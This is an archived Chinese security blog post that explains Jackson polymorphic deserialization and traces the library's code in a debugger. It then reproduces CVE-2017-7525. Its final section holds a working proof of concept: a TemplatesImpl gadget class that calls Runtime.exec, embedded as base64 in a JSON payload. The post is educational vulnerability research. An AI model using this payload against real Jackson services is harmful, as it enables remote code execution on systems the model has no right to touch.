---
title: Jackson反序列化
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/08/26/Jackson%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2025-08-26'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- Jackson
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:3c2d60cb660c916e93bea00a38cca38453dfdb4a965fcda63c65f8c5a8f2793a
---

> **原文标题**：Jackson反序列化
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/08/26/Jackson%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2025-08-26 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.08.26

更新2025.08.26

阅读**约 11 分钟**

标签**1**

## Jackson基础

### Jackson介绍

Jackson 是一个开源的Java序列化和反序列化工具，可以将 Java 对象序列化为 XML 或 JSON 格式的字符串，以及将 XML 或 JSON 格式的字符串反序列化为 Java 对象。

本次Jackson反序列化使用Jackson版本为2.7.9，导入依赖如下

```xml
<dependencies>
  <dependency>
    <groupId>com.fasterxml.jackson.core</groupId>
    <artifactId>jackson-databind</artifactId>
    <version>2.7.9</version>
  </dependency>
  <dependency>
    <groupId>com.fasterxml.jackson.core</groupId>
    <artifactId>jackson-core</artifactId>
    <version>2.7.9</version>
  </dependency>
  <dependency>
    <groupId>com.fasterxml.jackson.core</groupId>
    <artifactId>jackson-annotations</artifactId>
    <version>2.7.9</version>
  </dependency>
</dependencies>
```

### Jackson序列化及反序列化

首先我们自定义一个Person类

```java
public class Person {
    public int age;
    public String name;

    @Override
    public String toString(){
        return String.format("Person.age=%d, Person.name=%s", age, name);
    }
}
```

然后编写一个Jackson的序列化与反序列化的Demo。使用`writeValueAsString`方法可以将一个对象序列化为Json字符串，而使用`readValue`方法可以将一个字符串反序列化为一个Java对象，漏洞的触发点就在`readValue`处

```java
public class JacksonDemo {
    public static void main(String[] args) throws Exception {
        Person person = new Person();
        person.age = 18;
        person.name = "CurlySean";

        ObjectMapper mapper = new ObjectMapper();
        //序列化
        String json = mapper.writeValueAsString(person);
        System.out.println(json);
        //反序列化
        Person p2 = mapper.readValue(json, Person.class);
        System.out.println(p2);
    }
}
```

Person类序列化后的json字符串如下

```json
{"age":18,"name":"CurlySean"}
```

![Jackson反序列化](./images/01.webp)

### Jackson对于多态问题的解决

将一个多态类的某一个子类序列化后，再进行反序列化时，该怎么确保反序列化出的实例，是我们想要的那个实例呢？Jackson使用JacksonPolymorphicDeserialization机制来解决这个问题：

JacksonPolymorphicDeserialization即Jackson多态类的反序列化。在反序列化的过程中，如果类的成员变量不是举例类型，例如Object、Interface（接口）或Abstrack（抽象类），则可以在Json字符串中指定其具体类型，Jackson将生成具体类型的实例。即可以将具体子类的信息绑定在序列化的内容中，在后续的反序列化过程中，可以直接得到目标子类对象，其中有两种实现方式：

- DefaultTyping
- @JsonTypeInfo

#### DefaultTping

在Jackson中提供了enableDefaultTyping设置，其中包含了四个值：

1. JAVA_LANG_OBJECT
2. OBJECT_AND_NON_CONCRETE
3. NON_CONCRETE_AND_ARRAYS
4. NON_FINAL

在设置`enableDefalutTyping`时，默认`OBJECT_AND_NON_CONCRETE`

##### JAVA_LANG_OBJECT

JAVA_LANG_OBJECT：当被序列化或反序列化的类里的属性被声明为Object类型时，会对该Object类型的属性进行序列化和反序列化，并且明确规定类名

我们添加一个Hacker类

```java
public class Hacker {
    public String name = "xxx";
}
```

同时在Person类中，添加一个Object类型的属性

```java
public class Person {
    public int age;
    public String name;
    public Object hacker;

    @Override
    public String toString(){
        return String.format("Person.age=%d, Person.name=%s", age, name);
    }
}
```

新建一个`JAVA_LANG_OBJECTdemo.java`，添加`enableDefaultTyping()`，将其设置为JAVA_LANG_OBJECT

```java
public class JAVA_LANG_OBJECTdemo {
    public static void main(String[] args) throws IOException {
        Person person = new Person();
        person.age = 20;
        person.name = "CurlySean";
        person.hacker = new Hacker();

        ObjectMapper objectMapper = new ObjectMapper();
        objectMapper.enableDefaultTyping(ObjectMapper.DefaultTyping.JAVA_LANG_OBJECT);

        String json = objectMapper.writeValueAsString(person);
        System.out.println(json);

        Person p2 = objectMapper.readValue(json, Person.class);
        System.out.println(p2);
    }
}
```

运行后输出序列化json字符串如下。我们和未设置`JAVA_LANG_OBJECT`情况下的序列化字符串做一下对比，发现在设置`JAVA_LANG_OBJECT`时，Object类型的属性格式为`key:["全类名",{"key":"value"}]`（有点像fastjson中的`@Type`）

```java
//设置JAVA_LANG_OBJECT
{"age":20,"name":"CurlySean","hacker":["com.Jackson.Hacker",{"name":"xxx"}]}
//未设置JAVA_LANG_OBJECT
{"age":20,"name":"CurlySean","hacker":{"name":"xxx"}}
```

![Jackson反序列化](./images/02.webp)

##### OBJECT_AND_NON_CONCRETE

OBJECT_AND_NON_CONCRETE：除了`JAVA_LANG_OBJECT`的特征，在类中有Interface和Abstract时，也会将其序列化和反序列化（一切的前提是这些类本身就是合法的可序列化的对象）

我们添加一个Sex接口

```java
public interface Sex {
    public void setSex(int sex);
    public int getSex();
}
```

添加一个Sex接口的实现类`MySex`

```java
public class MySex implements Sex{
    int sex;

    @Override
    public void setSex(int sex) {
        this.sex = sex;
    }

    @Override
    public int getSex() {
        return sex;
    }
}
```

然后再Person类中添加sex属性

```java
public class Person {
    public int age;
    public String name;
    public Object hacker;
    public Sex sex;

    @Override
    public String toString(){
        return String.format("Person.age=%d, Person.name=%s", age, name);
    }
}
```

修改序列化和反序列化代码

```java
public class OBJECT_AND_NON_CONCRETEdemo {
    public static void main(String[] args) throws IOException {
        Person person = new Person();
        person.age = 20;
        person.name = "CurlySean";
        person.hacker = new Hacker();
        person.sex = new MySex();

        ObjectMapper objectMapper = new ObjectMapper();
        objectMapper.enableDefaultTyping(ObjectMapper.DefaultTyping.OBJECT_AND_NON_CONCRETE);

        String json = objectMapper.writeValueAsString(person);
        System.out.println(json);

        Person p2 = objectMapper.readValue(json, Person.class);
        System.out.println(p2);
    }
}
```

同样我们来对比一下在设置和没有设置情况下序列化字符串的区别

```java
//设置OBJECT_AND_NON_CONCRETE
{"age":20,"name":"CurlySean","hacker":["com.Jackson.Hacker",{"name":"xxx"}],"sex":["com.Jackson.MySex",{"sex":0}]}
//未设置OBJECT_AND_NON_CONCRETE
{"age":20,"name":"CurlySean","hacker":{"name":"xxx"},"sex":{"sex":0}}
```

![Jackson反序列化](./images/03.webp)

但是未设置`OBJECT_AND_NON_CONCRETE`时，反序列化的操作就不是那么顺利了，由于**接口类**的原因，并不能成功的反序列化，**抽象类**同理

![Jackson反序列化](./images/04.webp)

##### NON_CONCRETE_AND_ARRAYS

NON_CONCRETE_AND_ARRAYS：在除前面Object、接口类和抽象类以外，多支持了Array数组类型

同样编写测试代码

```java
public class NON_CONCRETE_AND_ARRAYSdemo {
    public static void main(String[] args) throws IOException {
        Person person = new Person();
        person.age = 20;
        person.name = "CurlySean";
        Hacker[] hackers = new Hacker[2];
        hackers[0] = new Hacker();
        hackers[1] = new Hacker();
        person.hacker = hackers;
        person.sex = new MySex();

        ObjectMapper objectMapper = new ObjectMapper();
        objectMapper.enableDefaultTyping(ObjectMapper.DefaultTyping.NON_CONCRETE_AND_ARRAYS);

        String json = objectMapper.writeValueAsString(person);
        System.out.println(json);

        Person p2 = objectMapper.readValue(json, Person.class);
        System.out.println(p2);
    }
}
```

设置`NON_CONCRETE_AND_ARRAYS`的情况下，数组类会在全类名前添加`[L`，代表这是一个Array类，value的内容格式为`["key1":"value1","key2":"value2"......]`

```json
{"age":20,"name":"CurlySean","hacker":["[Lcom.Jackson.Hacker;",[{"name":"xxx"},{"name":"xxx"}]],"sex":["com.Jackson.MySex",{"sex":0}]}
```

![Jackson反序列化](./images/05.webp)

##### NON_FINAL

NON_FINAL：在整个类中，除final外的属性都会被序列化和反序列化

在Person类中添加final的secret属性

```java
public class Person {
    public int age;
    public String name;
    public Object hacker;
    public Sex sex;
    final String secret="secret";

    @Override
    public String toString(){
        return String.format("Person.age=%d, Person.name=%s", age, name);
    }
}
```

修改测试Demo

```java
public class NON_FINALdemo {
    public static void main(String[] args) throws IOException {
        Person person = new Person();
        person.age = 20;
        person.name = "CurlySean";
        Hacker[] hackers = new Hacker[2];
        hackers[0] = new Hacker();
        hackers[1] = new Hacker();
        person.hacker = hackers;
        person.sex = new MySex();

        ObjectMapper objectMapper = new ObjectMapper();
        objectMapper.enableDefaultTyping(ObjectMapper.DefaultTyping.NON_FINAL);

        String json = objectMapper.writeValueAsString(person);
        System.out.println(json);

        Person p2 = objectMapper.readValue(json, Person.class);
        System.out.println(p2);
    }
}
```

运行后输出的json字符串如下，可以看到是十分详细了，但我们的final的secret属性并没有被序列化进来

```java
["com.Jackson.Person",{"age":20,"name":"CurlySean","hacker":["[Lcom.Jackson.Hacker;",[["com.Jackson.Hacker",{"name":"xxx"}],["com.Jackson.Hacker",{"name":"xxx"}]]],"sex":["com.Jackson.MySex",{"sex":0}]}]
```

![Jackson反序列化](./images/06.webp)

#### @JsonTypeInfo

`@JsonTypeInfo`注解是Jackson多态类绑定的一种方式，取值支持以下五种

- @JsonTypeInfo(use = JsonTypeInfo.Id.NONE)
- @JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)
- @JsonTypeInfo(use = JsonTypeInfo.Id.MINIMAL_CLASS)
- @JsonTypeInfo(use = JsonTypeInfo.Id.NAME)
- @JsonTypeInfo(use = JsonTypeInfo.Id.CUSTOM)

##### NONE

测试代码是一样的，主要是在Person类中配置

```java
public class NONETEST {
    public static void main(String[] args) throws IOException {
        Student student = new Student();
        student.age = 20;
        student.name = "CurlySean";
        student.friend = new Hacker();

        ObjectMapper objectMapper = new ObjectMapper();

        String json = objectMapper.writeValueAsString(student);
        System.out.println(json);

        Student s2 = objectMapper.readValue(json, Student.class);
        System.out.println(s2);
    }
}
```

新建一个Student类，给Object类型属性添加`@JsonTypeInfo`注解，并指定属性为`JsonTypeInfo.Id.NONE`

```java
public class Student {
    public int age;
    public String name;
    @JsonTypeInfo(use = JsonTypeInfo.Id.NONE)
    public Object friend;

    @Override
    public String toString(){
        return String.format("Student.age=%d, Student.name=%s", age, name);
    }
}
```

可以看到，设置和没有设置`JsonTypeInfo.Id.NONE`是一样的

```json
{"age":20,"name":"CurlySean","friend":{"name":"xxx"}}
```

![Jackson反序列化](./images/07.webp)

##### CLASS

修改Student类`@JsonTypeInfo`注解的值为`JsonTypeInfo.Id.CLASS`

```java
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)
```

运行后输出以下内容，其中为Object类的属性，多了`"@class":"com.Jackson.Hacker"`，即含有具体的全类名信息。并且我们可以看到，在反序列化出来的Object类型的属性，也可以对应上我们指定的类型

```json
{"age":20,"name":"CurlySean","friend":{"@class":"com.Jackson.Hacker","name":"xxx"}}
Student.age=20, Student.name=CurlySean , com.Jackson.Hacker@55f3ddb1
```

![Jackson反序列化](./images/08.webp)

那么在反序列化的过程中，如果使用了`JsonTypeInfo.Id.CLASS`进行修饰，那么就可以通过`@class`的方式指定类，进行相关的调用

##### MINIMAL_CLASS

同样修改Student类中对于Object类型属性所设置的`@JsonTypeInfo`注解值为`JsonTypeInfo.Id.MINIMAL_CLASS`

```java
@JsonTypeInfo(use = JsonTypeInfo.Id.MINIMAL_CLASS)
```

运行后查看输出，唯一的区别就是`@c`替换了`@class`，剩下的和`CLASS`注解值是一样的

```java
{"age":20,"name":"CurlySean","friend":{"@c":"com.Jackson.Hacker","name":"xxx"}}
Student.age=20, Student.name=CurlySean , com.Jackson.Hacker@18be83e4
```

![Jackson反序列化](./images/09.webp)

##### NAME

修改注解值为`JsonTypeInfo.Id.NAME`

```java
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME)
```

可以看到，在对于Object类属性序列化时，使用`"@type":"className"`的方式指定类，但是没有具体的包名，这也就导致了后面在反序列化时会报错，因此该设置值不能被反序列化利用

![Jackson反序列化](./images/10.webp)

##### JsonTypeInfo.Id.CUSTOM

其实这个值时提供给用户自定义的意思，我们是没办法直接使用的，需要手动写一个解析器才能配合使用，直接运行会抛出异常

##### 小结

根据前面的测试，当`@JsonTypeInfo`的注解值为以下两者之一，来修饰Object类的属性时，就可以用来触发Jackson反序列化漏洞

- JsonTypeInfo.Id.CLASS
- JsconTypeInfo.Id.MINIMAL_CLASS

### 类属性方法的调用

对于fastjson、snakeyaml等依赖，也是提供字符串与Java对象之间的转化。之前学习过，这两种依赖在反序列化的过程中，会调用对应类的构造方法和部分setter与getter方法进行对象属性的赋值，那么Jackson也是同理

这里看一下两种实现方式是否有区别

#### DefaultTyping

这里我们新增一个Teacher类

```java
public class Teacher {
    public int age;
    public String name;
    public Sex sex;

    @Override
    public String toString() {
        return String.format("Teacher.age=%d, Teacher.name=%s, %s", age, name, sex == null ? "null" : sex);
    }
}
```

为MySex类设置setter、getter与构造方法

```java
public class MySex implements Sex{
    int sex;
    public MySex(){
        System.out.println("Mysex.Constructor");
    }

    @Override
    public void setSex(int sex) {
        System.out.println("Mysex.setter");
        this.sex = sex;
    }

    @Override
    public int getSex() {
        System.out.println("Mysex.getter");
        return sex;
    }
}
```

编写测试代码，配置无参数的`enableDefaultTyping()`

```java
public class DeserializationTest {
    public static void main(String[] args) throws Exception {
        ObjectMapper objectMapper = new ObjectMapper();
        objectMapper.enableDefaultTyping();
        String json = "{\"age\":28,\"name\":\"CurlySean\",\"sex\":[\"com.Jackson.MySex\",{\"sex\":1}]}";
        Teacher teacher = objectMapper.readValue(json, Teacher.class);
        System.out.println(teacher);
    }
}
```

看到输出，可以知道在反序列化的过程中，调用了MySex类的setter方法与无参构造方法

![Jackson反序列化](./images/11.webp)

#### @JsonTypeInfo 注解

修改Teacher类，在Sex类的前面添加注解

```java
public class Teacher {
    public int age;
    public String name;
    @JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)
//    @JsonTypeInfo(use = JsonTypeInfo.Id.MINIMAL_CLASS)
    public Sex sex;

    @Override
    public String toString() {
        return String.format("Teacher.age=%d, Teacher.name=%s, %s", age, name, sex == null ? "null" : sex);
    }
}
```

在刚刚的测试代码中，将`objectMapper.enableDefaultTyping();`部分注释掉

运行后看到，和使用 DefaultTyping 是一样的

![Jackson反序列化](./images/12.webp)

### 反序列化调试分析

#### 调试分析

在将json字符串反序列化为Java对象的过程中，主要操作只有两步：

- 通过构造函数生成实例
- 通过setter方法设置实例属性值

我们给Teacher类添加一个构造函数，然后在Teacher类、MySex类的构造函数、setter方法和getter方法打断点

在readValue处打一个断点，我们进行调试分析

![Jackson反序列化](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1755832178227-e47a8287-dfdc-4042-931c-5b8a8ffdda03.png)

跟进到`_readMapAndClose`方法中，首先进行了JsonToken的初始化，然后调用了`deserialize`方法

![Jackson反序列化](./images/13.webp)

继续跟进`deserialize`方法，如果是在第一次初始化时，我们就会走到`vanillaDeserialize`方法处

![Jackson反序列化](./images/14.webp)

走入`vanillaDeserialize`，在该方法中首先调用了`createUsingDefault`方法，`this._defaultCreator.call`方法调用了对应类的无参构造方法并生成实例

![Jackson反序列化](./images/15.webp)

![Jackson反序列化](./images/16.webp)

接着我们回到`vanillaDeserialize`方法，这里会遍历我们Tearch类的属性值，从根据Json字符串解析的`key:Value`键值对中找到对应的值，调用`deserializeAndSet`方法，该方法用来调用对应属性的setter方法进行赋值

![Jackson反序列化](./images/17.webp)

跟进`deserializeAndSet`，继续跟进`deserialize`方法，这里判断该节点的数据类型是否为NULL，如果不为NULL，则继续判断`_valueTypeDeserializer`是否为NULL，如果不是NULL则继续调用`this._valueDeserializer.deserialize`方法

![Jackson反序列化](./images/18.webp)

在`VALUE_NUMBER_INT`为NULL的情况下调用`getIntValue`方法，否则调用`_parseInteger`，调用完成之后，会返回JSON键值对中的值

![Jackson反序列化](./images/19.webp)

![Jackson反序列化](https://cdn.jsdelivr.net/gh/CurlySean/blogImage@main/img/1755834612438-36b32453-13d0-4d46-8ba0-ecc8e394cbe9.png)

回到`deserializeAndSet`方法，接下来调用`this._field.set`，该方法就用来调用对应属性的setter方法了（在该属性有setter方法的前提下）

![Jackson反序列化](./images/20.webp)

对于name属性的设置，也是一样的。不一样的是，在我们对sex属性设置时，调用`deserialize`方法，我们会走到`deserializeWithType`方法处

![Jackson反序列化](./images/21.webp)

跟进`deserializeWithType`方法，因为sex的value值是一个数组，这里返回的result为null，因此后面我们会走到`deserializeTypedFromObject`方法

![Jackson反序列化](./images/22.webp)

跟进`deserializeTypedFromObject`，同样因为是数组，我们会走到else if中，这里调用了`_deserializeTypedUsingDefaultImpl`方法

![Jackson反序列化](./images/23.webp)

首先调用`_findDefaultImplDeserializer`方法，还是因为数组原因，并不会匹配任意一项，最后会调用`deserializeTypedFromAny`方法从已有类里去找

![Jackson反序列化](./images/24.webp)

跟进`deserializeTypedFromAny`，继续跟进`_deserialize`方法，该方法中调用`this._findDeserializer(ctxt, typeId);`找到了我们的`com.Jackson.MySex`类

![Jackson反序列化](./images/25.webp)

![Jackson反序列化](./images/26.webp)

接着就会调用`deserialize`方法，后续的流程就和之前所说一样了，有点那种递归的意思

![Jackson反序列化](./images/27.webp)

#### 小结

至此整个调用流程就结束了，同理使用DefaultTyping也是一样的。

简单来说，就是先调用构造函数，生成一个对应类的实例，然后根据JSON的内容，调用对应属性的SETTER方法进行赋值操作，和之前的fastjson反序化是挺像的，但是调用对应setter方法的限制应该是没有fastjson多

## Jackson反序列化漏洞

这里就不写Jackson反序列化漏洞的demo了，原理和fastjson等都是差不多的

### 前提条件

只要满足以下条件之一，就存在Jackson反序列化漏洞：

- 调用`ObjectMapper.enableDefaultTying`函数
- 对要进行反序列化类的属性配置了注解值为`JsonTypeInfo.Id.CLASS`的`@JsonTypeInfo`注解
- 对要进行反序列化类的属性配置了注解值为`JsonTypeInfo.Id.MINIMAL_CLASS`的`@JsonTypeInfo`注解

### Jackson反序列化CVE-2017-7525

该反序列化链是基于 TemplatesImpl 的利用链

#### 影响版本

该漏洞的影响版本如下：

- Jackson < 2.6.7.1
- Jackson < 2.7.9.1
- Jackson < 2.8.8.1

#### 限制条件

由于该链是基于 TemplatesImpl 的利用链，所以JDK版本为7u21或8u20，使用动态代理的链子

#### 漏洞

##### 漏洞复现

新建一个Test对象，如果不使用`enableDefaultTyping`方法，则需要配置`@JasonTypeInfo`注解

```java
public class Test {
    public Object object;
}
```

创建我们的恶意类，编译为class文件（本身想用javassit生成，但是感觉没有这个方便）

```java
public class calcTest extends AbstractTranslet {
    public calcTest(){
        try{
            Runtime.getRuntime().exec("calc");
        }catch (Exception e){}
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}
```

Poc如下

```java
public class Poc {
    public static void main(String[] args) throws Exception {
        String exp = readClassStr("G:\\tmp\\calcTest.class");
        String json = "{\"object\":" +
                "[\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\"," +
                "{\"transletBytecodes\":[\"" + exp + "\"],\"transletName\":\"CulrySean\",\"outputProperties\":{}}]}";
        System.out.printf(json);
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            mapper.readValue(json, Test.class);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public static String readClassStr(String cls) throws Exception{

        File file = new File(cls);
        FileInputStream fileInputStream = new FileInputStream(file);
        byte[] bytes = new byte[(int) file.length()];
        fileInputStream.read(bytes);
        String base64Encoded = DatatypeConverter.printBase64Binary(bytes);
        return base64Encoded;
    }
}
```

![Jackson反序列化](./images/28.webp)

看完Poc后，根据前面分析的会调用对应属性的setter方法进行赋值，但是这条链子明显和`getgetOutputProperties`方法有关，问了一下AI，说：在反序列化的特殊情况下，只有getter方法没有setter方法，会调用getter方法，可以仔细再去分析一下源码

##### 分析调试

我们在这里的漏洞分析调试，是对于`getgetOutputProperties`方法也就是getter方法触发的分析，对于TemplatesImpl 利用链，可以自行找文章分析或看我之前的文章

前面的部分我们不再调试，我们走到`vanilaDeserialize`方法处，一直步进到处理`outputProperties`方法处，在该方法中调用了`this._beanProperties.find`方法，我们看到`_beanProperties`的内容

```java
Properties=[uriresolver([simple type, class javax.xml.transform.URIResolver]), transletBytecodes([array type, component type: [array type, component type: [simple type, class byte]]]), stylesheetDOM([simple type, class com.sun.org.apache.xalan.internal.xsltc.DOM]), transletName([simple type, class java.lang.String]), outputProperties([map type; class java.util.Properties, [simple type, class java.lang.String] -> [simple type, class java.lang.String]])]
```

![Jackson反序列化](./images/29.webp)

`this._beanProperties.find`返回一个`SetterLessProperty`对象，从名字上看，就知道是在该属性值没有setter方法的情况下返回的对象，并且我们能在里面看到getter方法也就是`getgetOutputProperties`

![Jackson反序列化](./images/30.webp)

继续向下调用`prop.deserializeAndSet`，也就是`SetterlessProperty.deserializeAndSet`，跟进看一看，就可以发现，这里不再调用setter方法而是getter方法，因此可以触发我们的payload

![Jackson反序列化](./images/31.webp)

最后走到`getgetOutputProperties`方法触发漏洞

![Jackson反序列化](./images/32.webp)

#### 高版本JDK限制

在一些大版本下，JDK1.7、JDK1.8中的TemplatesImpl类是有所区别的

大版本下，无法触发payload的原因在于，新建TransletClassLoader类的代码中，调用了`_factory`属性，但是该属性为null，因此会抛出异常

同时在Jackson中也无法设置`_tfactory`，因为该属性没有对应的getter和setter方法

![Jackson反序列化](./images/33.webp)

#### 补丁修复

在调用 `BeanDeserializerFactory.createBeanDeserializer` 函数创建 Bean 反序列化器的时候，其中会调用 `checkIllegalTypes` 函数提取当前类名，然后使用黑名单进行过滤：

![Jackson反序列化](./images/34.webp)

[# Jackson](/tags/Jackson/)

[更新一篇
**EventListenerList触发任意toString**](/2025/08/27/EventListenerList%E8%A7%A6%E5%8F%91%E4%BB%BB%E6%84%8FtoString/)
[更早一篇
**RMI基础**](/2025/08/19/RMI%E5%9F%BA%E7%A1%80/)
